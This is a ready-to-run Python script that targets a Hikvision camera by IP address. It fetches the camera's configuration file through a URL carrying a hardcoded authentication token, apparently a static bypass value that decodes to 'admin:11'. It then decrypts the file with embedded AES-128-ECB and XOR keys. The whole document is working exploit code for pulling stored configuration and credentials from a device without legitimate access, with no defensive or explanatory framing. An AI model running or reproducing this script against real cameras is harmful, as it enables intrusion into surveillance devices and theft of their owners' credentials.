
#!/usr/bin/env python3

from pathlib import Path
import subprocess
import argparse
import urllib.request
import urllib.error


def main() -> None:

    # Parse camera IP argument
    parser = argparse.ArgumentParser(
        description="Download and decrypt Hikvision camera configuration"
    )
    parser.add_argument(
        "camera_ip",
        help="IP address of the Hikvision camera"
    )
    args = parser.parse_args()

    camera_ip = args.camera_ip

    # All files are stored in the current working directory
    raw_file = Path("configurationFile")
    padded_file = Path("configurationFile.padded")
    aes_file = Path("aes_decrypted.bin")
    final_file = Path("configuration_decrypted.bin")

    # Encryption keys
    aes_key_hex = "279977f62f6cfd2d91cd75b889ce0c9a"
    xor_key = bytes.fromhex("738B5544")

    # Step 1: Download configuration file
    url = (
        f"http://{camera_ip}/System/configurationFile"
        "?auth=YWRtaW46MTEK"
    )

    print(f"[+] Downloading configuration from {camera_ip}...")

    try:
        request = urllib.request.Request(
            url,
            headers={"User-Agent": "Mozilla/5.0"}
        )

        with urllib.request.urlopen(request, timeout=15) as response:
            data = response.read()

        if not data:
            raise RuntimeError("Downloaded file is empty")

        raw_file.write_bytes(data)

        print(f"[+] Download completed: {len(data)} bytes")

    except (urllib.error.URLError, TimeoutError, OSError) as e:
        raise SystemExit(f"[!] Download failed: {e}")

    # Step 2: Pad input data to a 16-byte boundary
    padding = (-len(data)) % 16
    padded_data = data + (b"\x00" * padding)

    padded_file.write_bytes(padded_data)

    print(f"[+] Original size: {len(data)}")
    print(f"[+] Added padding: {padding} bytes")
    print(f"[+] Prepared size: {len(padded_data)}")

    # Step 3: AES-128-ECB decryption
    print("[+] Decrypting AES-128-ECB...")

    try:
        subprocess.run(
            [
                "openssl",
                "enc",
                "-d",
                "-aes-128-ecb",
                "-in",
                str(padded_file),
                "-out",
                str(aes_file),
                "-K",
                aes_key_hex,
                "-nopad",
                "-nosalt",
            ],
            check=True,
        )
    except FileNotFoundError:
        raise SystemExit("[!] OpenSSL is not installed or not in PATH")
    except subprocess.CalledProcessError as e:
        raise SystemExit(f"[!] OpenSSL decryption failed: {e}")

    # Step 4: Remove trailing null bytes and apply repeating XOR
    aes_data = aes_file.read_bytes().rstrip(b"\x00")

    result = bytes(
        b ^ xor_key[i % len(xor_key)]
        for i, b in enumerate(aes_data)
    )

    # Step 5: Save final decrypted configuration
    final_file.write_bytes(result)

    print("\n[+] Decryption completed successfully!")
    print(f"[+] Output: {final_file.resolve()}")
    print(f"[+] Decrypted size: {len(result)} bytes")


if __name__ == "__main__":
    main()
